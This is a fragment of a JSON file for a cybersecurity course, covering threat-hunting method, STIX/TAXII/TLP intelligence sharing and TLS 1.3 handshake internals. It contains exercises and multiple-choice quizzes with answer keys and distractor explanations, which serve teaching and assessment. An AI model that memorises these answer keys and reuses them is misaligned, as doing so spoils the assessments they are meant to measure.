            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"40\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"90\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">hypothesis</text><line x1=\"160\" y1=\"62\" x2=\"195\" y2=\"62\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"200,62 190,57 190,67\" fill=\"hsl(217 32% 30%)\"/><rect x=\"200\" y=\"40\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"270\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">collect data</text><line x1=\"340\" y1=\"62\" x2=\"375\" y2=\"62\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"380,62 370,57 370,67\" fill=\"hsl(217 32% 30%)\"/><rect x=\"380\" y=\"40\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"450\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">analyze</text><line x1=\"520\" y1=\"62\" x2=\"555\" y2=\"62\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"560,62 550,57 550,67\" fill=\"hsl(217 32% 30%)\"/><rect x=\"560\" y=\"40\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"630\" y=\"67\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">finding/detect</text><line x1=\"630\" y1=\"84\" x2=\"630\" y2=\"130\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"630\" y1=\"130\" x2=\"90\" y2=\"130\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"90\" y1=\"130\" x2=\"90\" y2=\"94\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"90,84 85,94 95,94\" fill=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"148\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">iterate: new hypothesis from findings</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>The 5-step threat hunting loop</h4><ol><li><strong>Hypothesis</strong>: a focused, testable claim grounded in ATT&amp;CK or recent intel (not 'let us look for bad stuff').</li><li><strong>Data check</strong>: verify you actually collect the telemetry needed (for example, Windows Event 4698 or Sysmon logs).</li><li><strong>Baseline</strong>: measure what is normal across your fleet (which scheduled tasks IT deploys everywhere).</li><li><strong>Investigate anomalies</strong>: inspect rare outliers (a one-off task running PowerShell from <code>C:\\Users\\Public</code>).</li><li><strong>Outcome</strong>: whether you find an intruder or not, record the result, fix telemetry blind spots, and automate good queries into SIEM detections.</li></ol><h4>Common traps</h4><ul><li>Running a broad query across 412 servers without baselining normal IT tasks drowns you in thousands of benign rows.</li></ul></div>",
          "simple": {
            "title": "Baseline then anomaly",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">hypothesis</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">baseline</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">anomaly</text></svg>"
          },
          "recall": "Hunt = Hypothesis -> Data -> Baseline -> Anomaly -> Outcome (new automated detection or closed visibility gap). Baseline normal before chasing outliers.",
          "quiz": [
            {
              "q": "In the artifact, what makes the 6 db-prod matches worth escalating rather than dismissing?",
              "o": [
                "They are the smallest count in the result set",
                "The parent process (w3wp.exe) and off-hours timing break the SCCM baseline pattern for task creation on database servers",
                "They occurred on exactly three servers, which is a round number",
                "schtasks is never legitimate on production servers"
              ],
              "a": 1,
              "why": "Anomaly value comes from deviation against an established baseline; wrong parent process, wrong host role, wrong hour. Counts alone mean nothing.",
              "d": {
                "0": "Smallest count is a statistical accident; six hits on database servers from a web worker is meaningful because of what it is, not how few; count-based reasoning is exactly what the baseline exists to replace.",
                "2": "Three servers being a round number is numerology; the diagnostic features are parent process, host role and timing; pattern features, not arithmetic aesthetics.",
                "3": "schtasks is created constantly by legitimate management tooling; the claim is false on its face and would have the team tune away real signal; legitimacy is a distribution, not a boolean."
              }
            },
            {
              "q": "A two-week hunt for SMB admin-share lateral movement finds nothing anomalous. Best outcome?",
              "o": [
                "The hunt failed and its documentation should be deleted",
                "Convert the hypothesis and queries into a standing detection and record the coverage gained",
                "Repeat the same hunt monthly, indefinitely",
                "Escalate to the IR team anyway as a precaution"
              ],
              "a": 1,
              "why": "A documented negative result with reusable queries is exactly how hunts mature into detections; coverage knowledge is the deliverable.",
              "d": {
                "0": "Deleting the documentation orphans the queries and the coverage knowledge; the hunt's product is the record; deletion converts institutional effort into personal memory.",
                "2": "Repeating monthly without converting to a detection burns analyst hours re-discovering the same null; the hunt matured into a rule; running it again by hand is process debt.",
                "3": "Escalating a verified-null hunt to IR manufactures an incident; negative results with good telemetry are a success state, not a precaution flag."
              }
            },
            {
              "q": "New intel says your sector is targeted via malicious ISO attachments. Your hunt hypothesis should be what?",
              "o": [
                "Block all ISO files at the mail gateway immediately",
                "Test whether ISO-mounted execution already occurred: processes launched from mounted ISO drive paths with explorer or cmd as parent",
                "Wait for antivirus vendors to publish signatures",
                "Scan endpoints for the exact ISO filenames named in the report"
              ],
              "a": 1,
              "why": "A hunt tests for the technique in your own telemetry; mounted-ISO execution is observable and generic; filename blocklists die with the campaign.",
              "d": {
                "0": "Blocking ISOs at the gateway is prevention, not hunting; and it fails against the next container format; the hunt question is whether the technique already operated in your estate.",
                "2": "Waiting for signatures inverts the hunting value proposition; your own telemetry can answer now; signature dependence is the mindset hunting exists to escape.",
                "3": "Scanning for the report's exact filenames is IoC-thinking; filenames rotate per campaign; the observable technique (mounted-ISO execution) is stable, which is what the hypothesis should encode."
              }
            },
            {
              "q": "Fresh intel describes ISO-lure phishing campaigns. Applying the l2 phishing lesson (user-reported mail as both signal and bias), design the hunt's data scope so the baseline is honest.",
              "o": [
                "Only mailboxes of users who clicked in past campaigns; they are the proven risk",
                "All user-reported mail plus non-reported delivery telemetry (gateway logs, attachment sandbox verdicts); the l2 lesson is that user reports are a biased sample; the baseline needs both reported and silently-delivered mail to separate 'users report well' from 'delivery is clean'",
                "Only the mail gateway's block list; user reports are noisy",
                "A random 10 percent mailbox sample to keep the query fast"
              ],
              "a": 1,
              "why": "Report-driven data over-samples vigilant users and under-samples silent delivery; honest baselines combine user reports with gateway-side telemetry so the hunt tests the technique, not the reporting culture.",
              "d": {
                "0": "Past clickers are a biased training set; reporting behavior correlates with vigilance, not with targeting; the hunt needs the population, not the cautionary tales.",
                "2": "Block lists show what was stopped, never what arrived; the baseline question is about delivery composition, which block lists structurally cannot answer.",
                "3": "Sampling trades honesty for speed on a query that runs in minutes at mailbox scale; and a 10 percent sample systematically misses low-volume campaign mail; the compromise is unnecessary."
              }
            }
          ]
        },
        {
          "id": "sharing",
          "title": "Sharing & standards: STIX, TAXII, enrichment",
          "mins": 12,
          "puzzle": {
            "q": "A partner shares a STIX bundle: 900 indicators, TLP:GREEN, no confidence values, no valid_from, descriptions like 'bad domain'. Your enrichment pipeline scores 40 of them as present in your own last-90-days telemetry. A teammate wants to block all 900 'for safety'. What is the actual question the 40-versus-900 gap answers; and what does blocking the other 860 cost?",
            "hint": "Which set has evidence in YOUR environment, and what does an untargeted block do to a network's users?",
            "answer": "The 40 corroborated indicators carry your-environment evidence; that is the question: not 'are these bad' but 'have we seen them, and does context support action'. The other 860 are not necessarily clean; they are unevaluated; blocking them wholesale imports someone else's context as yours, and at scale unenriched blocking manufactures false positives (CDN IPs, shared hosting, aged domains) that erode the blocklist's credibility and the network's tolerance for it."
          },
          "analogy": {
            "model": "Indicator sharing is borrowed book reviews: a partner hands you 900 reviews of books you have never read; a few describe books already on your own shelf (your telemetry), the rest describe books from libraries you have never visited.",
            "breaks": "A bad review of a book you will never read costs nothing; a block of an IP that hosts your own vendor's SaaS costs an outage; indicators act on shared infrastructure, unlike books. And reviews age: a domain flagged bad in March may be re-registered and innocent by December, so valid_from is not metadata, it is the expiry date on the review."
          },
          "practice": {
            "worked": "Processing the artifact object field by field: confidence 20; low, a nudge not a verdict. valid_from 2026-12-20; five days old, fresh enough to hunt with. TLP:AMBER; share within the community only; redistribution constraints are legal, not advisory. Pattern: single IPv4; a weak indicator type that rotates. Description: C2 endpoint, hardcoded fallback, crew31 loader v3; behavioral context that suggests a hunt (the hardcoded-fallback pattern from the network forensics lesson) rather than a block. The handling order: enrich, corroborate, then act; and the marking constrains every hop after yours.",
            "step2": "Nearly finished: enrichment shows the IP resolved last week to a CDN edge that also serves three of your SaaS providers. One judgment remains: state the block decision and the monitoring decision, and why they differ for this indicator.",
            "step2sol": "Do not block; shared CDN edge means collateral damage is certain. Do monitor: alert on connections to it from processes that are not the known SaaS clients, and revisit if the CDN assignment changes. Shared-infrastructure indicators get surveillance, not walls; the decision follows from what else lives at the address, which is exactly what enrichment is for.",
            "step3": "Half done: your team must publish its first shared indicator set under TLP:AMBER. Finish the quality bar: define the mandatory fields and the minimum evidence standard each published indicator must meet.",
            "step3sol": "Mandatory: typed pattern, valid_from, confidence with stated basis, TLP marking, description with behavioral context, and an observed-in-our-environment flag with first and last seen. Evidence bar: an indicator ships only if observed in your telemetry or verified in a second source; nothing publishes on single-feed faith. The bar exists because your name rides every object: low-quality sharing ends invitations, and standards are how sharing communities stay alive.",
            "blank": "Blank slate: design your organization's indicator-consumption policy: the scoring rubric for incoming STIX objects, the action matrix (block, alert, hunt, ignore) by confidence and corroboration, and the TLP handling rules for each marking; one page, citable in an audit."
          },
          "critique": {
            "brief": "A SOC engineer automates feed ingestion. The pipeline is technically correct and quietly poisoned by one design choice.",
            "code": "FEED PIPELINE v1\n1. Poll TAXII collection hourly.\n2. For each new indicator: create block rule\n   on perimeter firewall.\n3. Rules expire after 90 days.\n4. Report: blocked-connections count as\n   success metric.",
            "fix": "Blocking every indicator before enrichment turns the perimeter into a feed dump; shared infrastructure and aged indicators produce user-visible false positives, and the success metric rewards exactly the noise: a blocked CDN edge looks like 10,000 saves. Correct: enrich and score first, act on the corroborated subset, monitor the rest; and measure precision (blocks that were right) alongside volume. The broken assumption: ingestion equals protection; unvetted automated blocking is how security tooling teaches the business to route around it."
          },
          "intro": "<p>Threat intel only helps when teams can exchange it safely and consistently. <strong>STIX</strong> is the JSON format for describing threats and relationships, <strong>TAXII</strong> is the HTTPS transport protocol that moves STIX bundles, and <strong>TLP</strong> (Traffic Light Protocol) defines who is allowed to see what you share.</p>",
          "artifact": {
            "caption": "STIX 2.1 indicator object (TAXII collection response)",
            "type": "code",
            "body": "{\n  \"type\": \"indicator\", \"spec_version\": \"2.1\", \"id\": \"indicator--a1b2c3d4\",\n  \"pattern\": \"[ipv4-addr:value = '198.51.100.7']\",\n  \"pattern_type\": \"stix\",\n  \"valid_from\": \"2026-12-20T00:00:00Z\",\n  \"labels\": [\"malicious-activity\"],\n<span class=\"err\">  \"confidence\": 20,</span>\n  \"description\": \"C2 endpoint, hardcoded fallback, crew31 loader v3\",\n  \"object_marking_refs\": [\"marking-definition--TLP:AMBER\"]\n}\n<span class=\"cm\"># TAXII 2.1 serves this over REST: /collections/{id}/objects/</span>",
            "notes": "<p><span class=\"an\">Read</span>The fields that matter are confidence, valid_from and the marking. Low confidence plus TLP:AMBER means enrich and verify before blocking; and share results only within the trusted group, never publicly.</p>"
          },
          "explain": "<div class=\"explain\"><h4>STIX, TAXII, and TLP in plain English</h4><ul><li><strong>STIX 2.1</strong>: a structured JSON schema for threat objects (<code>indicator</code>, <code>malware</code>, <code>threat-actor</code>) and the <code>relationship</code> links between them, including confidence scores and validity windows.</li><li><strong>TAXII</strong>: the standard HTTPS API protocol used to push or pull STIX bundles between organizations and SIEMs/TIPs.</li><li><strong>TLP (Traffic Light Protocol)</strong>:<ul><li><strong>TLP:RED</strong>: named recipients only (do not share even with other internal teams).</li><li><strong>TLP:AMBER</strong>: share within your organization on a need-to-know basis (<code>AMBER+STRICT</code> = org only, no clients).</li><li><strong>TLP:GREEN</strong>: share with your broader security community/peers, not publicly.</li><li><strong>TLP:CLEAR</strong>: public, unrestricted sharing.</li></ul></li></ul><h4>Common traps</h4><ul><li>Never auto-block a raw partner feed that lacks confidence scores and expiration dates; stale or shared CDN IPs will break your own business apps.</li></ul></div>",
          "simple": {
            "title": "Format and transport",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">STIX objects</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">TAXII moves</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">enrich first</text></svg>"
          },
          "recall": "STIX = structured JSON format, TAXII = HTTPS transport, TLP = sharing rules (RED/AMBER/GREEN/CLEAR). Always enrich and vet external feeds before auto-blocking.",
          "quiz": [
            {
              "q": "You receive the STIX object in the artifact. What is the correct operational response?",
              "o": [
                "Block the IP on every perimeter device immediately",
                "Note low confidence (20) and TLP:AMBER; enrich against your own logs and reputation sources, verify exposure, share only within the trusted group",
                "Republish it publicly since it arrived in a feed",
                "Ignore any object with confidence below 100"
              ],
              "a": 1,
              "why": "Confidence and marking are handling instructions, not noise: low confidence demands verification, TLP:AMBER restricts redistribution.",
              "d": {
                "0": "Immediate blocking ignores both fields designed to prevent it; confidence 20 says verify, and TLP:AMBER says the sharing community agreed this is sensitive; a perimeter block is also the bluntest possible response to a single uncorroborated IP.",
                "2": "Public republishing violates the marking; TLP:AMBER limits redistribution to the community that received it; a feed arriving with markings does not launder those markings away.",
                "3": "Confidence scores inform action thresholds; ignoring low-confidence objects discards most of what feeds produce; the correct handling is corroboration, not a cutoff."
              }
            },
            {
              "q": "Which statement correctly separates STIX from TAXII?",
              "o": [
                "STIX transports data, TAXII describes it",
                "STIX is the object and relationship format; TAXII is the HTTPS-based protocol that exchanges STIX content between systems",
                "Both are SIEM query languages for indicators",
                "TAXII replaced STIX in 2021"
              ],
              "a": 1,
              "why": "Format versus transport is the separation: STIX defines what an indicator is, TAXII defines how collections of them move.",
              "d": {
                "0": "The transport and format roles are swapped; STIX describes, TAXII moves; remembering which is which matters because you configure them differently (parsers versus clients).",
                "2": "Neither is a query language; SIEM queries are their own domain; STIX patterns describe indicators, TAXII moves collections, and the distinction is format versus protocol.",
                "3": "Both standards are current and complementary; STIX 2.1 content over TAXII 2.1 transport is the deployed pattern; 'replaced' misunderstands their division of labor."
              }
            },
            {
              "q": "A feed supplies 50,000 file hashes per day with no context. Before automating blocks, the most important step is what?",
              "o": [
                "Ingest all of them; volume proves feed quality",
                "Enrich and score: match against your own telemetry and reputation sources, then act only on the scoped, high-confidence subset",
                "Block only the hashes longer than 64 characters",
                "Request a discount from the feed vendor"
              ],
              "a": 1,
              "why": "Unenriched bulk indicators produce false positives at machine speed; only the subset corroborated by your environment or reputation data is block-ready.",
              "d": {
                "0": "Volume measures the vendor's output, not your risk; 50,000 unenriched hashes per day is indistinguishable from 50,000 random hashes without corroboration; ingestion is not validation.",
                "2": "Hash length is a property of the algorithm (MD5, SHA-1, SHA-256); filtering by length selects algorithms, not threat; shorter hashes are simply older indicators, not safer ones.",
                "3": "Vendor pricing is not an enrichment step; the question asks what makes bulk indicators actionable, which is corroboration against your environment and reputation data."
              }
            },
            {
              "q": "A peer shares 200 phishing-kit domains from last month's campaign, TLP:GREEN, no valid_from. Reusing the l2 phishing lesson on domain aging, what is the correct handling?",
              "o": [
                "Block all 200 immediately; phishing domains are always malicious",
                "Enrich for current registration state and hosting, weighting by age; the l2 lesson is that phishing domains decay fast (re-registered, retired); stale phishing indicators without valid_from deserve verification, not action, because today's innocent re-registered domain is tomorrow's false positive",
                "Forward them all to the mail gateway's allow list for comparison",
                "Discard them; a month-old phishing indicator is worthless"
              ],
              "a": 1,
              "why": "Phishing infrastructure has the shortest useful life of any indicator class; without valid_from, age must be reconstructed before the set can act, and decay; not perpetual malice; is the expected state.",
              "d": {
                "0": "Phishing domains are malicious at birth and innocent at resale; blocking all 200 guarantees blocking re-registered innocents; the decay curve, not a fixed verdict, is the l2 lesson.",
                "2": "Allow-list comparison is backwards for unverified indicators; allow lists are for known-good, and this set is unverified in both directions; the handling question is current state, not list membership.",
                "3": "Worthless is as wrong as always-malicious; aged indicators still feed retro-hunting (did we see these while they were live?) and pattern analysis; the decay curve changes how they act, not whether they have value."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "The board asks: are we a target for nation-state actors, and what would an incident cost us? Deliverable?",
          "o": [
            "A tactical indicator feed for the SOC",
            "A strategic assessment: sector targeting, likely impact scenarios, and investment options with costs",
            "A Diamond Model chart of last quarter's incidents",
            "A red team report from an external provider"
          ],
          "a": 1,
          "why": "Board questions are strategic: they need likelihood, impact and decision options; not indicators or engagement artifacts.",
          "d": {
            "0": "A tactical indicator feed serves the SOC's daily triage; a board question about targeting likelihood and incident cost needs likelihood, impact and decision options, which indicators cannot supply.",
            "2": "A Diamond chart of past incidents describes what already happened; the board asked a forward-looking question about risk and cost, which is strategic territory.",
            "3": "A red team report measures your defenses against an emulated adversary; valuable, but it answers 'how do we respond', not 'are we a target and what would it cost'."
          }
        },
        {
          "q": "Diamond Model: you hold the VPS ASN used by one incident's C2. The pivot is what?",
          "o": [
            "Victim; survey users on the same subnet",
            "Infrastructure; search telemetry and passive DNS for other hosts on that ASN serving similar payloads",
            "Adversary; profile the crew's funding and affiliates",
            "Capability; detonate the sample in a sandbox again"
          ],
          "a": 1,
          "why": "Infrastructure is the corner you can query at machine scale; shared hosting exposes related C2, staging and delivery nodes.",
          "d": {
            "0": "Surveying victims on the same subnet interviews the corner you already know; the ASN is the new, machine-queryable corner; victim-side surveying scales linearly and yields narrative, not infrastructure.",
            "2": "Profiling funding and affiliates is long-cycle strategic work that pivots on nothing queryable; the Diamond's power is pivoting from the observable corner first, and infrastructure is observable at scale.",
            "3": "Re-detonating the sample re-examines the capability you already hold; it finds nothing new about who else uses the same infrastructure, which is what a pivot is for."
          }
        },
        {
          "q": "A hunt starts from fresh intel on T1053.005 abuse. Correct data scope?",
          "o": [
            "Only endpoints; servers are patched and admin-managed",
            "30+ days of process telemetry across servers, with a baseline of legitimate scheduled-task creation to compare against",
            "The SIEM's last 24 hours for freshness",
            "Only hosts with existing malware detections"
          ],
          "a": 1,
          "why": "Baseline plus duration is what separates hunting from alert triage: you need the normal pattern to recognize the abnormal one.",
          "d": {
            "0": "Endpoints-only excludes exactly the server fleet where T1053.005 abuse pays off; scheduled-task persistence is a server-side technique; scoping the data to where the technique lives is the first hunting decision.",
            "2": "24 hours of SIEM data is alert-triage depth, not hunt depth; without weeks of history there is no baseline, and without a baseline the matches are uninterpretable.",
            "3": "Hunting only where malware already fired tests the detection you already have; the hunt's value is finding the technique where nothing alerted yet."
          }
        },
        {
          "q": "A STIX indicator arrives: confidence 20, TLP:AMBER, single IPv4. Handling?",
          "o": [
            "Block globally and share publicly to maximize impact",
            "Enrich and validate against your own telemetry; share only within the TLP:AMBER community",
            "Queue it for next quarter's review cycle",
            "Convert it to TAXII format before acting"
          ],
          "a": 1,
          "why": "Low confidence requires corroboration before blocking; the TLP marking legally binds redistribution to the amber community.",
          "d": {
            "0": "Blocking globally on confidence 20 skips the verification the score demands; and 'share publicly' violates the TLP:AMBER marking, which binds redistribution to the receiving community.",
            "2": "Quarterly review queues an actionable, fresh indicator behind bureaucracy; low confidence means verify, not shelve; enrichment takes minutes, not months.",
            "3": "TAXII is the transport the object likely arrived over; converting formats changes nothing about the handling decision; confidence and marking drive that, not serialization."
          }
        },
        {
          "q": "Why anchor detections on ATT&CK techniques rather than IoC lists alone?",
          "o": [
            "ATT&CK is vendor-backed while IoC feeds are commercial",
            "IoCs rotate per campaign while techniques persist; technique coverage survives infrastructure changes and exposes detection gaps systematically",
            "ATT&CK maps one-to-one onto firewall rules",
            "IoC lists cannot be ingested by a SIEM"
          ],
          "a": 1,
          "why": "Behavior outlives infrastructure; technique coverage measurement also tells you which adversary stages your stack cannot see.",
          "d": {
            "0": "Vendor backing is marketing, not detection longevity; the question is why technique anchoring survives infrastructure rotation, which no vendor relationship explains.",
            "2": "ATT&CK describes adversary behavior, not network policy; a one-to-one firewall mapping confuses a behavioral catalog with an access-control list.",
            "3": "IoC lists ingest into SIEMs routinely; that was never the weakness; the weakness is that specific indicators rot while techniques persist."
          }
        }
      ]
    },
    {
      "id": "advcrypto",
      "title": "Advanced Cryptography & PKI Operations",
      "code": "PKI",
      "skill": "Trace a TLS 1.3 handshake message by message, operate PKI issuance and revocation correctly, and plan a hybrid post-quantum migration with crypto-agility.",
      "blurb": "TLS 1.3 internals, PKI issuance and revocation, Signal-style E2EE, post-quantum agility.",
      "tags": "tls 1.3 handshake pki ocsp crl ml-kem signal e2ee double ratchet crypto-agility",
      "subs": [
        {
          "id": "tlshandshake",
          "title": "TLS 1.3 handshake internals",
          "mins": 13,
          "puzzle": {
            "q": "A capture shows the ServerHello arriving 4ms after the ClientHello; with the Certificate message already encrypted. Your teammate checks the server clock, suspects time synchronization, then gives up: the server is sending encrypted traffic before we agreed on keys? Reconstruct the order: how can the certificate be encrypted, and what does the 4ms gap actually measure?",
            "hint": "TLS 1.3's key share arrives in the FIRST flight; what does the server already know by message two?",
            "answer": "The 4ms is normal single-round-trip TLS 1.3: both sides sent key shares in the first flight, so the shared secret exists before the server's second flight; which is why Certificate, CertificateVerify and Finished all travel encrypted. Nothing is wrong with the clock; the teammate applied the TLS 1.2 mental model (plaintext certificate, then key exchange) to a protocol that deliberately reordered the steps. The gap measures network latency, not cryptography."
          },
          "analogy": {
            "model": "TLS 1.2's handshake is a formal introduction: names exchanged, documents shown in the open, then a private room booked. TLS 1.3 is two people who each brought a padlock to the first meeting: they exchange locks in the open, snap them shut on a shared key, and everything after; including the ID documents; passes inside the locked channel.",
            "breaks": "Padlocks are physical and unforgeable; key agreement rests on math whose strength depends on the group chosen. The model also hides that early data (0-RTT) shortcuts even the lock exchange; which is exactly where replay risk enters. And the model suggests secrecy of the padlock design matters; in crypto, only the key does; the protocol itself is public."
          },
          "practice": {
            "worked": "Walking the trace, one job per message: ClientHello carries cipher suites and the x25519 key share; the client commits to nothing secret yet. ServerHello returns the server's share; both sides can now compute the shared secret. EncryptedExtensions arrives under the new keys. Certificate; still proves identity, but now confidential. CertificateVerify; the transcript signature; the binding moment this module's challenge question asks about. Finished; both sides confirm the same transcript. NewSessionTicket; resumption material enabling PSK and 0-RTT. Every message has exactly one job; knowing the jobs is what makes anomaly spotting possible.",
            "step2": "Nearly finished: you must explain to an auditor why forward secrecy is now mandatory. One judgment remains: state the property precisely, and what a captured session dump is worth to an attacker who later steals the server's long-term private key.",
            "step2sol": "Forward secrecy: session keys derive from ephemeral (EC)DHE shares that are erased after the handshake, so a stolen long-term key decrypts no past sessions; it only enables future impersonation until revoked. The captured dump is worth nothing to the key thief unless they also recorded the ephemeral secrets, which existed only in memory at handshake time; that asymmetry is exactly why RSA key transport had to die.",
            "step3": "Half done: your organization runs one TLS 1.3-only service and one legacy service still accepting TLS 1.2 RSA key-transport suites. Finish the migration plan: the risk statement for each, the client-population question that decides feasibility, and the cutover test.",
            "step3sol": "TLS 1.3-only service: risk is legacy clients failing (old embedded devices, old libraries); enumerate the client population from access logs' TLS versions before cutover. Legacy service: risk is forward-secrecy-free sessions whose captures decrypt on key theft; the risk statement writes itself from this lesson. Cutover test: scan from a matrix of representative clients, assert TLS 1.3 negotiated and no static-RSA suites offered, and monitor handshake-failure rates for two weeks.",
            "blank": "Blank slate: write the TLS configuration review checklist for a public API: minimum version, required key-exchange properties, the cipher suite policy and its rationale, certificate requirements, and the three handshake anomalies your monitoring should alert on; each anomaly defined by the message-level signature that reveals it."
          },
          "critique": {
            "brief": "A configuration review note approves this setup. One line quietly disables the property the whole design exists for.",
            "code": "TLS 1.3-only listener. Excellent.\nOne addition for legacy scanner compatibility:\n  ssl_ecdh_curve X25519:secp384r1\n  ssl_session_tickets on;\n  ssl_session_timeout 24h;\n  ssl_early_data on;   # 0-RTT for speed\nAll modern, all good.",
            "fix": "Enabling 0-RTT without application-layer replay protection re-introduces the early-data risk this lesson flags: 0-RTT lacks server freshness input, so captured requests replay within the ticket window; safe only for idempotent requests, and the configuration cannot know which are. Correct: enable 0-RTT only with an application guarantee (or reject non-idempotent methods early), and note that 24-hour tickets extend the resumption-trust window accordingly. The broken assumption: a protocol feature that exists must be safe to enable everywhere."
          },
          "intro": "<p><strong>TLS 1.3</strong> made HTTPS both faster and safer than TLS 1.2. It cuts the handshake down to <strong>1 round-trip (1-RTT)</strong>, removes weak legacy ciphers and static RSA key exchange, makes <strong>Perfect Forward Secrecy (PFS)</strong> mandatory, and encrypts the server certificate so eavesdroppers cannot read it in plaintext.</p>",
          "artifact": {
            "caption": "TLS 1.3 ClientHello/ServerHello trace (abbreviated)",
            "type": "log",
            "body": "ClientHello\n  cipher_suites: TLS_AES_256_GCM_SHA384, TLS_AES_128_GCM_SHA256\n  key_share: x25519 (client ephemeral pubkey, 32B)\n  supported_versions: TLS 1.3\nServerHello\n  key_share: x25519 (server ephemeral pubkey)  <span class=\"kw\">-&gt; shared secret via ECDHE</span>\n{EncryptedExtensions} {Certificate} {CertificateVerify} {Finished}\n<span class=\"err\"># CertificateVerify signs the handshake transcript with the cert's key</span>\nNewSessionTicket -&gt; resumption via PSK (0-RTT possible)\n<span class=\"cm\"># server auth = chain + signature over transcript; client cert optional</span>",
            "notes": "<p><span class=\"an\">Read</span>ECDHE gives forward secrecy: capture today's traffic, steal tomorrow's server key, and the sessions stay secret. CertificateVerify binds the certificate to this exact handshake transcript, killing replay of old handshakes.</p>"
          },
          "diagram": {
            "title": "TLS 1.3 message flow",
            "svg": "<svg viewBox=\"0 0 720 200\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"30\" width=\"100\" height=\"30\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"90\" y=\"50\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">client</text><rect x=\"580\" y=\"30\" width=\"100\" height=\"30\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"630\" y=\"50\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">server</text><line x1=\"90\" y1=\"60\" x2=\"90\" y2=\"185\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"630\" y1=\"60\" x2=\"630\" y2=\"185\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"90\" y1=\"90\" x2=\"630\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"90,90 100,85 100,95\" fill=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"84\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">ClientHello (key_share)</text><line x1=\"630\" y1=\"120\" x2=\"90\" y2=\"120\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"90,120 100,115 100,125\" fill=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"114\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">ServerHello (key_share)</text><rect x=\"120\" y=\"138\" width=\"480\" height=\"36\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"161\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">EncryptedExtensions · Certificate · CertificateVerify · Finished</text></svg>"
          },
